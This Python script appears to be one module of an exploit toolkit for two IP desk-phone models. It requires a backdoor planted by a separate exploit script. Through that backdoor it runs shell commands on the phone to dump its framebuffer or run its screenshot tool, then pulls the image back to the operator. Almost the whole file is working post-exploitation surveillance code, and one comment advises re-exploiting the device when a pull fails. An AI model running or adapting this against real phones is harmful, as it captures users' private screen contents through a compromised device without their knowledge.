#!/usr/bin/env python3
"""
03screenshot.py — grab what the phone's panel currently shows.

7841: dumps the panel framebuffer (phys 0x461a0000, 264x162x u16, grey in low
byte, 0x00=white, origin bottom-right) via phwrite + base64 readback through
the CGI.

8845: runs the stock `screenshot --enc=raw` tool (composited 800x480 BGRA,
1.5 MB) and pulls it via gzip + one-shot PUT (pull_put).

Writes a PNG (or PGM/PPM fallback if PIL is missing).

Usage: python3 03screenshot.py [out.png] [--device auto|7841|8845]
"""

import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import helpers.phone as ph  # noqa: E402
import helpers.device as dv  # noqa: E402

PHYS, SIZE, W, H = "461a0000", 85536, 264, 162
W2, H2 = 800, 480


def save_grey(grey, out):
    try:
        from PIL import Image
        Image.frombytes("L", (W, H), grey).save(out)
        print("[+] wrote", out)
    except ImportError:
        pgm = out.rsplit(".", 1)[0] + ".pgm"
        with open(pgm, "wb") as f:
            f.write(b"P5\n%d %d\n255\n" % (W, H))
            f.write(grey)
        print("[+] wrote", pgm, "(PIL missing — PGM fallback)")


def shot_7841(out):
    raw = b""
    for attempt in range(3):
        ph.pcmd("/tmp/phwrite -dumpphys %s,%d >/dev/null 2>&1" % (PHYS, SIZE))
        raw = ph.pull_b64("/tmp/phys.raw")
        if len(raw) >= SIZE:
            break
    ph.ensure(len(raw) >= SIZE, "readback too small (%d B) — retry or check phwrite" % len(raw))
    # grey = low byte, row 0 is the BOTTOM of the panel -> flip vertically
    grey = bytes(raw[row * (W * 2) + x * 2] for row in range(H - 1, -1, -1) for x in range(W))
    save_grey(grey, out)


def shot_8845(out):
    ph.pcmd("rm -f /tmp/snap.raw; screenshot --enc=raw /tmp/snap.raw >/dev/null 2>&1; "
            "ls -l /tmp/snap.raw | awk '{print $5}'")
    raw = ph.pull_put("/tmp/snap.raw", "snap.raw")
    ph.ensure(len(raw) >= W2 * H2 * 4,
              "screenshot pull too small (%d B) — VC wedged? reboot + re-exploit" % len(raw))
    try:
        from PIL import Image
        Image.frombytes("RGBA", (W2, H2), raw[:W2 * H2 * 4], "raw", "BGRA").convert("RGB").save(out)
        print("[+] wrote", out)
    except ImportError:
        ppm = out.rsplit(".", 1)[0] + ".ppm"
        b, g, r = raw[0::4], raw[1::4], raw[2::4]
        with open(ppm, "wb") as f:
            f.write(b"P6\n%d %d\n255\n" % (W2, H2))
            f.write(bytes(bytearray(zip(r, g, b))))
        print("[+] wrote", ppm, "(PIL missing — PPM fallback)")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("out", nargs="?", default="panel.png")
    ap.add_argument("--target", default=None, help="phone IP (default: $PHONE_IP)")
    ap.add_argument("--device", choices=["auto", "7841", "8845"], default=None,
                    help="phone model (default: $PHONE_DEVICE or autodetect)")
    a = ap.parse_args()
    out = a.out
    if a.target:
        ph.TARGET = a.target
    ph.ensure(ph.TARGET, "no phone IP: --target or export PHONE_IP")
    ph.ensure(ph.alive(), "backdoor not alive — run 00exploit.py first")
    prof = dv.resolve(a.device, ph.TARGET)
    if prof["screenshot"] == "screenshot-tool":
        shot_8845(out)
    else:
        shot_7841(out)


if __name__ == "__main__":
    main()
